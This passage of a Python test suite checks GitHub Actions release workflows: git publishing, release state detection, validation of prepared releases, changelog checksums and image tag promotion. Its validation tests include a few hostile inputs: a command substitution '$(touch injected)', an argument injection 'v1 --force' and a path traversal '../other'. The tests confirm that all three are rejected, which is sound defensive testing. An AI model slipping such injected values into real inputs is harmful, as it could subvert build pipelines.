        run(["git", "update-index", "--cacheinfo", f"160000,{'2' * 40},lib"], self.work)
        outputs, bundle = self.prepare()
        result = self.publish(release, outputs, bundle)
        self.assertNotEqual(result.returncode, 0)
        self.assertEqual(result.stderr.split("Nothing was pushed:\n", 1)[1].split(), ["lib"])
        self.assert_nothing_published(source)

    def test_invalid_inputs_are_refused(self):
        release = self.clone("release")
        source = self.git("rev-parse", "HEAD")
        outputs, bundle = self.prepare()
        for message, env in (
            ("must be full lowercase commit SHAs", {"RELEASE_COMMIT_SHA": outputs["commit-sha"][:7]}),
            ("must be full lowercase commit SHAs", {"RELEASE_COMMIT_SHA": outputs["commit-sha"].upper()}),
            ("must be full lowercase commit SHAs", {"RELEASE_SOURCE_SHA": "main"}),
            ("The release tag is not a valid tag name", {"RELEASE_TAG": ""}),
            ("The release tag is not a valid tag name", {"RELEASE_TAG": "v1 --force"}),
            ("The target branch is not a valid branch name", {"RELEASE_TARGET_BRANCH": ""}),
            ("The target branch is not a valid branch name", {"RELEASE_TARGET_BRANCH": "main..x"}),
        ):
            with self.subTest(env=env):
                result = self.publish(release, outputs, bundle, **env)
                self.assertNotEqual(result.returncode, 0)
                self.assertIn(message, result.stderr)
                self.assert_nothing_published(source)


class GitStateTests(ReleaseRepositoryTestCase):
    def state(self, tag, commit_sha="", prefix="v", repo=None, **env):
        result, outputs = self.script(STATE_SCRIPT, repo or self.work, **{
            "RELEASE_TAG": tag, "RELEASE_COMMIT_SHA": commit_sha, "RELEASE_VERSION": tag.removeprefix(prefix), **env,
        })
        self.assertEqual(result.returncode, 0, result.stderr)
        return outputs

    def release(self, *tags, annotated=False):
        for tag in tags:
            options = ["-a", "-m", "Release"] if annotated else []
            run(["git", "-c", "user.name=Release Test", "-c", "user.email=test@example.invalid", "tag", *options, tag], self.work)
            run(["git", "push", "--quiet", "origin", f"refs/tags/{tag}"], self.work)

    def test_action_always_runs_the_check(self):
        block = step(ROOT / "release/git-state/action.yml", "Check published release", 4)
        for line in (
            "      id: state\n",
            "      if: always()\n",
            "        RELEASE_TAG: ${{ inputs.tag }}\n",
            "        RELEASE_COMMIT_SHA: ${{ inputs.commit-sha }}\n",
            "        RELEASE_VERSION: ${{ inputs.version }}\n",
            "        RELEASE_BRANCH: ${{ inputs.branch }}\n",
            "        RELEASE_TOKEN: ${{ inputs.token }}\n",
            '      run: bash "${RELEASE_ACTION_PATH}/state.sh"',
        ):
            self.assertIn(line, block)

    def test_release_is_published_only_when_the_remote_tag_is_at_the_expected_commit(self):
        head = self.git("rev-parse", "HEAD")
        self.assertEqual(self.state("v1.2.3", head)["published"], "false")
        self.release("v1.2.3")
        self.assertEqual(self.state("v1.2.3", head)["published"], "true")
        self.assertEqual(self.state("v1.2.3", "0" * 40)["published"], "false")
        # Without a commit, no release was created in this run, whatever tags exist.
        self.assertEqual(self.state("v1.2.3")["published"], "false")

    def test_annotated_tag_is_compared_by_its_commit(self):
        self.release("v1.2.3", annotated=True)
        self.assertEqual(self.state("v1.2.3", self.git("rev-parse", "HEAD"))["published"], "true")

    def test_local_tag_that_was_never_pushed_is_not_published(self):
        run(["git", "tag", "v1.2.3"], self.work)
        self.assertEqual(self.state("v1.2.3", self.git("rev-parse", "HEAD"))["published"], "false")

    def test_release_that_was_not_created_is_not_published(self):
        self.release("v1.2.3")
        self.assertEqual(self.state("", self.git("rev-parse", "HEAD"))["published"], "false")
        # No remote is read for a release that was not created, so a remote that cannot be read does not matter.
        self.assertEqual(self.state("v1.2.3", RELEASE_REMOTE=str(self.root / "missing.git"))["published"], "false")

    def test_remote_that_cannot_be_read_fails_instead_of_skipping_the_promotion(self):
        self.release("v1.2.3")
        result, outputs = self.script(STATE_SCRIPT, self.work, **{
            "RELEASE_TAG": "v1.2.3", "RELEASE_COMMIT_SHA": self.git("rev-parse", "HEAD"), "RELEASE_VERSION": "1.2.3",
            "RELEASE_REMOTE": str(self.root / "missing.git"), "RELEASE_STATE_ATTEMPTS": "2", "RELEASE_STATE_RETRY_SECONDS": "0",
        })
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("it is unknown whether v1.2.3 was published", result.stderr)
        self.assertEqual(outputs["published"], "false")

    def test_outputs_that_cannot_be_written_fail_instead_of_skipping_the_promotion(self):
        self.release("v1.2.3")
        result = run(["bash", str(STATE_SCRIPT)], self.work, git_env(
            GITHUB_OUTPUT=str(self.root / "missing" / "output"),
            RELEASE_TAG="v1.2.3", RELEASE_COMMIT_SHA=self.git("rev-parse", "HEAD"), RELEASE_VERSION="1.2.3",
        ), check=False)
        self.assertNotEqual(result.returncode, 0)
        self.assertNotIn("published=true", result.stdout)

    def test_token_is_not_left_in_the_checkout(self):
        self.release("v1.2.3")
        outputs = self.state("v1.2.3", self.git("rev-parse", "HEAD"), RELEASE_TOKEN="synthetic-token-value")
        self.assertEqual(outputs["published"], "true")
        self.assertNotIn("synthetic-token-value", (self.work / ".git/config").read_text())

    def test_moving_tags_follow_the_newest_release_of_each_series(self):
        head = self.git("rev-parse", "HEAD")
        cases = (
            # released tags, tag checked, expected latest/major/minor
            (("v2026.12.3",), "v2026.12.3", ("true", "true", "true")),
            (("v2026.12.3", "v2026.12.4"), "v2026.12.3", ("false", "false", "false")),
            (("v2026.11.9", "v2026.12.0"), "v2026.11.9", ("false", "false", "true")),
            (("v2026.12.3", "v2027.1.0"), "v2026.12.3", ("false", "true", "true")),
            (("v1.4.0", "v1.4.1", "v1.10.0", "v2.0.0"), "v1.4.1", ("false", "false", "true")),
            (("v1.4.9", "v1.4.10"), "v1.4.9", ("false", "false", "false")),
            (("v1.4.10", "v1.4.9"), "v1.4.10", ("true", "true", "true")),
            # Release candidates, other prefixes and tags that are not versions are not releases.
            (("v1.4.0", "v1.4.1-rc1", "v9.9.9-build", "release-9.9.9", "nightly", "v10"), "v1.4.0", ("true", "true", "true")),
            (("release-1.4.0", "release-1.5.0", "v9.9.9"), "release-1.4.0", ("false", "false", "true")),
        )
        for index, (tags, tag, expected) in enumerate(cases):
            with self.subTest(tags=tags, tag=tag):
                for existing in self.remote("tag", "--list").split():
                    self.remote("tag", "--delete", existing)
                    run(["git", "tag", "--delete", existing], self.work)
                self.release(*tags, annotated=index % 2 == 1)
                prefix = "release-" if tag.startswith("release-") else "v"
                outputs = self.state(tag, head, prefix=prefix)
                self.assertEqual(outputs["published"], "true")
                self.assertEqual((outputs["tag-latest"], outputs["tag-major"], outputs["tag-minor"]), expected)

    def test_branch_tags_follow_the_newest_release_of_the_branch(self):
        head = self.git("rev-parse", "HEAD")
        self.release("v1.2.3")

        def tag_branch(tag, commit_sha, branch):
            outputs = self.state(tag, commit_sha, RELEASE_BRANCH=branch)
            return outputs["tag-latest"], outputs["tag-branch"]

        self.assertEqual(tag_branch("v1.2.3", head, "main"), ("true", "true"))
        self.assertEqual(tag_branch("v1.2.3", head, ""), ("true", "true"))
        # A newer version is released from another branch; main still points to this release.
        other = self.clone("other")
        run(["git", "checkout", "--quiet", "-b", "release-v2"], other)
        commit(other, "Release 2.0.0")
        run(["git", "tag", "v2.0.0"], other)
        run(["git", "push", "--quiet", "origin", "release-v2", "refs/tags/v2.0.0"], other)
        newer = self.git("rev-parse", "HEAD", repo=other)
        self.assertEqual(tag_branch("v1.2.3", head, "main"), ("false", "true"))
        for branch in ("", "mai", "release-v2", "missing"):
            with self.subTest(branch=branch):
                self.assertEqual(tag_branch("v1.2.3", head, branch), ("false", "false"))
        # Once main moves past the release, only the newest release takes the branch tags.
        commit(self.work, "docs: merged after the release")
        run(["git", "push", "--quiet", "origin", "main"], self.work)
        self.assertEqual(tag_branch("v1.2.3", head, "main"), ("false", "false"))
        commit(other, "docs: merged after the newer release")
        run(["git", "push", "--quiet", "origin", "release-v2"], other)
        self.assertEqual(tag_branch("v2.0.0", newer, "release-v2"), ("true", "true"))
        # A release that is not on the remote takes nothing.
        self.assertEqual(self.state("v9.9.9", head, RELEASE_BRANCH="main")["tag-branch"], "false")
        self.assertEqual(self.state("v2.0.0", head, RELEASE_BRANCH="release-v2")["tag-branch"], "false")

    def test_version_that_cannot_be_compared_keeps_the_moving_tags(self):
        self.release("vnext", "v1.2.3", "v9.9.9")
        head = self.git("rev-parse", "HEAD")
        for tag, version in (("vnext", "next"), ("v1.2.3", ""), ("v1.2.3", "2.0.0")):
            with self.subTest(tag=tag, version=version):
                outputs = self.state(tag, head, RELEASE_VERSION=version)
                self.assertEqual((outputs["published"], outputs["tag-latest"], outputs["tag-major"], outputs["tag-minor"]), ("true", "true", "true", "true"))


SOURCE_SHA = "0123456789abcdef0123456789abcdef01234567"
RELEASE_SHA = "89abcdef0123456789abcdef0123456789abcdef"


def prepared_release(**fields):
    release = {
        "version": "2026.12.3",
        "tag": "v2026.12.3",
        "commit-sha": RELEASE_SHA,
        "source-commit-sha": SOURCE_SHA,
        "bundle-artifact": "source-code-release-bundle",
        "changelog-artifact": "source-code-release-changelog",
        "changelog-sha256": "0" * 64,
    }
    if fields.get("changelog-artifact") == "":
        release["changelog-sha256"] = ""
    return json.dumps(release | fields)


class PreparedReleaseTests(unittest.TestCase):
    def read(self, prepared, publish="true", update_release="false", changelog="false", make_target="", push_git="true"):
        block = step(RELEASE, "Read the prepared release", 6)
        with tempfile.TemporaryDirectory() as temp:
            output = Path(temp) / "output"
            output.touch()
            env = git_env(
                GITHUB_OUTPUT=str(output), PREPARED_RELEASE_PUBLISH=publish, PREPARED_RELEASE=prepared,
                UPDATE_RELEASE_ENABLED=update_release, CHANGELOG_ENABLED=changelog, MAKE_TARGET=make_target,
                PUSH_GIT=push_git,
            )
            result = run(["bash", "-c", script(block)], temp, env, check=False)
            return result, dict(line.split("=", 1) for line in output.read_text().splitlines())

    def test_fields_of_a_prepared_release_become_step_outputs(self):
        for fields in (
            {},
            {"version": "1.4.0", "tag": "v1.4.0"},
            {"version": "0.1.0", "tag": "0.1.0"},
            {"version": "1.2.3", "tag": "release-1.2.3", "changelog-artifact": ""},
            # A release without a commit tags the source commit and has no bundle.
            {"commit-sha": SOURCE_SHA, "bundle-artifact": ""},
        ):
            with self.subTest(fields=fields):
                result, outputs = self.read(prepared_release(**fields))
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual(outputs, json.loads(prepared_release(**fields)))

    def test_switch_and_prepared_release_must_come_together(self):
        result, outputs = self.read(prepared_release(), publish="false")
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("prepared-release is set but prepared-release-publish is false", result.stderr)
        self.assertEqual(outputs, {})
        result, outputs = self.read("")
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("prepared-release-publish is true but prepared-release is empty", result.stderr)
        self.assertEqual(outputs, {})

    def test_malformed_prepared_releases_fail(self):
        cases = (
            ("not json", "is not the JSON"),
            ("[]", "is not the JSON"),
            ('"v2026.12.3"', "is not the JSON"),
            (json.dumps({"version": "2026.12.3"}), "is not the JSON"),
            (prepared_release(version=20261203), "is not the JSON"),
            (prepared_release(version="2026.12.3\nx", tag="v2026.12.3\nx"), "invalid version or tag"),
            (prepared_release(**{"commit-sha": RELEASE_SHA + "\n" + RELEASE_SHA}), "invalid commit SHA"),
            (prepared_release(**{"bundle-artifact": "bundle\nother"}), "invalid artifact name"),
            (prepared_release(version="2026.12.3 $(touch injected)", tag="v2026.12.3 $(touch injected)"), "invalid version or tag"),
            (prepared_release(version=""), "invalid version or tag"),
            (prepared_release(tag="v2026.12.4"), "invalid version or tag"),
            (prepared_release(version="1..2", tag="v1..2"), "invalid version or tag"),
            (prepared_release(**{"commit-sha": RELEASE_SHA[:7]}), "invalid commit SHA"),
            (prepared_release(**{"source-commit-sha": "main"}), "invalid commit SHA"),
            (prepared_release(**{"bundle-artifact": "../other"}), "invalid artifact name"),
            (prepared_release(**{"changelog-artifact": "a b"}), "invalid artifact name"),
            (prepared_release(**{"bundle-artifact": ""}), "names a release commit but no bundle artifact"),
            (prepared_release(**{"changelog-sha256": ""}), "invalid changelog checksum"),
            (prepared_release(**{"changelog-sha256": "0" * 63}), "invalid changelog checksum"),
            (prepared_release(**{"changelog-sha256": "Z" * 64}), "invalid changelog checksum"),
            (prepared_release(**{"changelog-artifact": "", "changelog-sha256": "0" * 64}), "invalid changelog checksum"),
            # A release prepared by a version of the Build workflow without the field.
            (json.dumps({key: value for key, value in json.loads(prepared_release()).items() if key != "changelog-sha256"}), "is not the JSON"),
        )
        for prepared, message in cases:
            with self.subTest(prepared=prepared):
                result, outputs = self.read(prepared)
                self.assertNotEqual(result.returncode, 0)
                self.assertIn(message, result.stderr)
                self.assertEqual(outputs, {})

    def test_github_release_needs_the_prepared_changelog(self):
        result, _ = self.read(prepared_release(**{"changelog-artifact": ""}), update_release="true")
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("update-release-enabled requires changelog-enabled to be true in the Build workflow", result.stderr)
        result, _ = self.read(prepared_release(), update_release="true")
        self.assertEqual(result.returncode, 0, result.stderr)

    def test_inputs_that_a_prepared_release_cannot_honor_fail(self):
        result, outputs = self.read(prepared_release(**{"changelog-artifact": ""}), changelog="true")
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("changelog-enabled is set, but the prepared release has no changelog", result.stderr)
        self.assertEqual(outputs, {})
        result, outputs = self.read(prepared_release(), make_target="release-version")
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("make-target-pre-push does not run for a prepared release", result.stderr)
        self.assertEqual(outputs, {})
        result, outputs = self.read(prepared_release(), push_git="false")
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("push-git: false cannot publish a prepared release", result.stderr)
        self.assertEqual(outputs, {})
        result, _ = self.read(prepared_release(), changelog="true", update_release="true")
        self.assertEqual(result.returncode, 0, result.stderr)

    def read_changelog(self, text, checksum):
        block = step(RELEASE, "Read the prepared changelog", 6)
        self.assertIn("          CHANGELOG_SHA256: ${{ steps.prepared.outputs.changelog-sha256 }}\n", block)
        with tempfile.TemporaryDirectory() as temp:
            changelog = Path(temp) / "CHANGELOG.md"
            changelog.write_text(text)
            output = Path(temp) / "output"
            output.touch()
            env = git_env(GITHUB_OUTPUT=str(output), CHANGELOG_FILE=str(changelog), CHANGELOG_SHA256=checksum)
            return run(["bash", "-c", script(block)], temp, env, check=False), output.read_text()

    def test_prepared_changelog_becomes_the_release_notes(self):
        notes = "## 2026.12.3\n\n- fix: one\n- feat: two\n"
        result, output = self.read_changelog(notes, hashlib.sha256(notes.encode()).hexdigest())
        self.assertEqual(result.returncode, 0, result.stderr)
        first, *body, last = output.splitlines()
        self.assertEqual(first, f"content<<{last}")
        self.assertEqual("\n".join(body) + "\n", notes)

    def test_changelog_that_another_job_replaced_is_refused(self):
        notes = "## 2026.12.3\n\n- fix: one\n"
        result, output = self.read_changelog(notes + "- feat: added by another job\n", hashlib.sha256(notes.encode()).hexdigest())
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("The prepared changelog is not the one the Build workflow generated", result.stderr)
        self.assertEqual(output, "")


class ReleaseFlowTests(unittest.TestCase):
    def test_release_made_by_this_workflow_keeps_its_steps_and_order(self):
        workflow = RELEASE.read_text()
        order = [
            workflow.index(f"      - name: {name}\n") for name in (
                "checkout repository", "Download artifact", "Determine commit SHA", "Select version outputs",
                "set version in file", "run make target before push", "release changelog",
                "push git version", "update github release",
            )
        ]
        self.assertEqual(order, sorted(order))
        for line in (
            "        if: inputs.version-strategy == 'semver' && !inputs.prepared-release-publish\n",
            "        if: inputs.version-strategy == 'calver' && !inputs.prepared-release-publish\n",
        ):
            self.assertIn(line, workflow)
        for name, condition in (
            ("Download artifact", "inputs.download-artifact && !inputs.prepared-release-publish"),
            ("set version in file", "${{ !inputs.prepared-release-publish }}"),
            ("run make target before push", "inputs.make-target-pre-push != '' && !inputs.prepared-release-publish"),
            ("release changelog", "inputs.changelog-enabled && !inputs.prepared-release-publish"),
            ("push git version", "inputs.push-git && !inputs.prepared-release-publish"),
            ("update github release", "inputs.update-release-enabled && inputs.push-git && !inputs.prepared-release-publish"),
        ):
            with self.subTest(step=name):
                self.assertIn(f"        if: {condition}\n", step(RELEASE, name, 6))
        self.assertIn(
            "          VERSION: ${{ steps.prepared.outputs.version || steps.release_version_semver.outputs.version"
            " || steps.release_version_calver.outputs.version }}\n",
            step(RELEASE, "Select version outputs", 6),
        )

    def test_images_are_promoted_only_for_a_prepared_release(self):
        workflow = RELEASE.read_text()
        name = "Require a prepared release to promote images"
        # The first step, so the job fails before it checks out, calculates or pushes anything.
        steps = workflow.split("\n    steps:\n", 1)[1]
        self.assertEqual(re.search(r"^      - (.*)$", steps, re.M).group(1), f"name: {name}")
        block = step(RELEASE, name, 6)
        self.assertIn("        if: inputs.image-digests != '' && !inputs.prepared-release-publish\n", block)
        self.assertNotIn("continue-on-error", block)
        with tempfile.TemporaryDirectory() as temp:
            result = run(["bash", "-c", script(block)], temp, check=False)
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("::error::image-digests needs prepared-release-publish: true.", result.stderr)
        section = re.search(r'See "([^"]+)" in the root README\.md', result.stderr).group(1)
        self.assertIn(f"\n## {section}\n", (ROOT / "README.md").read_text())
        # The one promotion left waits until the prepared release is on the remote.
        self.assertEqual(workflow.count("uses: $/buildx-bake/promote\n"), 1)
        self.assertIn("        uses: $/buildx-bake/promote\n", step(RELEASE, "promote prepared release images", 6))

    def test_prepared_release_checkout_keeps_no_credentials(self):
        checkout = step(RELEASE, "checkout repository", 6)
        for line in (
            "          fetch-depth: ${{ inputs.prepared-release-publish && 1 || inputs.fetch-depth }}\n",
            "          fetch-tags: ${{ !inputs.prepared-release-publish && inputs.fetch-tags }}\n",
            "          submodules: ${{ !inputs.prepared-release-publish && inputs.submodules }}\n",
            "          persist-credentials: ${{ !inputs.prepared-release-publish }}\n",
            "          token: ${{ !inputs.prepared-release-publish && secrets.checkout-token || secrets.GITHUB_TOKEN }}\n",
        ):
            self.assertIn(line, checkout)
        workflow = RELEASE.read_text()
        # The token that may push to the release branch reaches the checkout of the other path and the publish step only.
        self.assertEqual(workflow.count("secrets.checkout-token"), 2)
        self.assertIn(
            "          token: ${{ secrets.checkout-token || secrets.GITHUB_TOKEN }}\n",
            step(RELEASE, "publish prepared release", 6),
        )
        self.assertIn("          token: ${{ github.token }}\n", step(RELEASE, "check published release", 6))

    def test_release_state_reads_the_branch_the_release_was_pushed_to(self):
        target = "${{ github.ref_type == 'tag' && github.event.repository.default_branch || github.ref_name }}"
        self.assertIn(f"          target-branch: {target}\n", step(RELEASE, "publish prepared release", 6))
        self.assertIn(f"          branch: {target}\n", step(RELEASE, "check published release", 6))

    def test_prepared_release_is_pushed_as_the_build_reported_it(self):
        block = step(RELEASE, "publish prepared release", 6)
        for line in (
            "        if: inputs.push-git && inputs.prepared-release-publish\n",
            "        uses: $/release/git-publish\n",
            "          tag: ${{ steps.prepared.outputs.tag }}\n",
            "          commit-sha: ${{ steps.prepared.outputs.commit-sha }}\n",
            "          source-commit-sha: ${{ steps.prepared.outputs.source-commit-sha }}\n",
            "          expected-source-commit-sha: ${{ steps.determine_sha.outputs.sha }}\n",
            "          bundle-path: ${{ runner.temp }}/release-prepared/bundle/release.bundle\n",
            "          target-branch: ${{ github.ref_type == 'tag' && github.event.repository.default_branch || github.ref_name }}\n",
            "          allowed-files: ${{ format('{0} {1}', inputs.git-add-files, steps.prepared.outputs.changelog-artifact != ''"
            " && inputs.changelog-output || '') }}\n",
        ):
            self.assertIn(line, block)
        download = step(RELEASE, "Download the prepared release bundle", 6)
        self.assertIn("        continue-on-error: true\n", download)
        self.assertIn("          path: ${{ runner.temp }}/release-prepared/bundle\n", download)

    def test_prepared_release_publishes_nothing_before_the_tag_is_on_the_remote(self):
        workflow = RELEASE.read_text()
        order = [
            workflow.index(f"      - name: {name}\n") for name in (
                "publish prepared release", "check published release", "Download artifact for the prepared release",
                "promote prepared release images", "update github release of the prepared release",
            )
        ]
        self.assertEqual(order, sorted(order))
        state = step(RELEASE, "check published release", 6)
        for line in (
            "        id: published\n",
            "        if: always() && inputs.prepared-release-publish\n",
            "        uses: $/release/git-state\n",
            "          tag: ${{ steps.prepared.outputs.tag }}\n",
            "          commit-sha: ${{ steps.prepared.outputs.commit-sha }}\n",
            "          version: ${{ steps.prepared.outputs.version }}\n",
        ):
            self.assertIn(line, state)
        for name, condition in (
            ("Download artifact for the prepared release", "inputs.download-artifact"),
            ("promote prepared release images", "inputs.image-digests != ''"),
            ("update github release of the prepared release", "inputs.update-release-enabled"),
        ):
            with self.subTest(step=name):
                self.assertIn(
                    f"        if: always() && steps.published.outputs.published == 'true' && {condition}\n",
                    step(RELEASE, name, 6),
                )

    def test_started_promotion_and_release_update_finish_when_the_run_is_cancelled(self):
        for action in ("buildx-bake/promote/action.yml", "release/update/action.yml"):
            with self.subTest(action=action):
                steps = (ROOT / action).read_text().split("\n  steps:\n", 1)[1]
                names = re.findall(r"\n    - name: (.*)\n", "\n" + steps)
                self.assertTrue(names)
                for name in names:
                    self.assertIn("      if: ${{ !failure() }}\n", step(ROOT / action, name, 4), name)

    def test_late_release_does_not_take_the_moving_tags_back(self):
        promote = step(RELEASE, "promote prepared release images", 6)
        for line in (
            "          version: ${{ steps.prepared.outputs.version }}\n",
            "          tag-latest: ${{ steps.published.outputs.tag-latest }}\n",
            "          tag-major: ${{ steps.published.outputs.tag-major }}\n",
            "          tag-minor: ${{ steps.published.outputs.tag-minor }}\n",
            "          additional-tags: ${{ steps.additional_image_tags.outputs.tags }}\n",
        ):
            self.assertIn(line, promote)
        self.assertIn(
            "          make-latest: ${{ inputs.update-release-make-latest && steps.published.outputs.tag-latest == 'true' }}\n",
            step(RELEASE, "update github release of the prepared release", 6),
        )
        workflow = RELEASE.read_text()
        for output in ("tag-latest", "tag-major", "tag-minor"):
            self.assertIn(f"      {output}: ${{{{ steps.published.outputs.{output} }}}}\n", workflow)
            self.assertIn(f"        value: ${{{{ jobs.release.outputs.{output} }}}}\n", workflow)

    def test_branch_image_tags_are_added_once_the_release_is_pushed(self):
        block = step(RELEASE, "Choose the additional image tags of the prepared release", 6)
        for line in (
            "        id: additional_image_tags\n",
            "        if: always() && steps.published.outputs.published == 'true' && inputs.image-digests != ''\n",
            "          TAG_LATEST: ${{ steps.published.outputs.tag-latest }}\n",
            "          TAG_BRANCH: ${{ steps.published.outputs.tag-branch }}\n",
            "          IMAGE_ADDITIONAL_TAGS: ${{ inputs.image-additional-tags }}\n",
        ):
            self.assertIn(line, block)
        workflow = RELEASE.read_text()
        self.assertLess(
            workflow.index("      - name: check published release\n"),
            workflow.index("      - name: Choose the additional image tags of the prepared release\n"),
        )
        self.assertLess(
            workflow.index("      - name: Choose the additional image tags of the prepared release\n"),
            workflow.index("      - name: promote prepared release images\n"),
        )
        cases = (
            # tag-latest, tag-branch, image-additional-tags, ref, tags
            ("true", "true", "dev", "refs/heads/main", "dev,main,refs-heads-main"),
            ("true", "true", "", "refs/heads/main", "main,refs-heads-main"),
            ("false", "true", "dev", "refs/heads/release/1.x", "release-1.x,refs-heads-release-1.x"),
            ("true", "false", "dev,stable", "refs/heads/main", "dev,stable"),
            ("false", "false", "dev", "refs/heads/main", ""),
            # A block scalar ends in a line break; the output must stay one line.
            ("true", "true", "dev\nstable\n", "refs/heads/main", "dev,stable,,main,refs-heads-main"),
            ("true", "false", "dev\r\n", "refs/heads/main", "dev,,"),
            # A release started from a tag is pushed to the default branch.
            ("true", "true", "", "refs/tags/deploy/1", "deploy-1,refs-tags-deploy-1"),
        )
        for tag_latest, tag_branch, additional, ref, expected in cases:
            with self.subTest(tag_latest=tag_latest, tag_branch=tag_branch, additional=additional, ref=ref):
                with tempfile.TemporaryDirectory() as temp:
                    output = Path(temp) / "output"
                    output.touch()
                    result = run(["bash", "-c", script(block)], temp, git_env(
                        GITHUB_OUTPUT=str(output), GITHUB_REF=ref, TAG_LATEST=tag_latest, TAG_BRANCH=tag_branch,
                        IMAGE_ADDITIONAL_TAGS=additional,
                    ), check=False)
                    self.assertEqual(result.returncode, 0, result.stderr)
                    self.assertEqual(output.read_text(), f"tags={expected}\n")

    def test_release_notes_and_tag_follow_the_prepared_release(self):
        update = step(RELEASE, "update github release of the prepared release", 6)
        self.assertIn("          tag: ${{ inputs.update-release-tag || steps.prepared.outputs.tag }}\n", update)
        self.assertIn("          body: ${{ steps.prepared_changelog.outputs.content }}\n", update)
        self.assertIn(
            "      changelog: ${{ steps.prepared_changelog.outputs.content || steps.release_changelog.outputs.content }}\n",
            RELEASE.read_text(),
        )


if __name__ == "__main__":
    unittest.main()
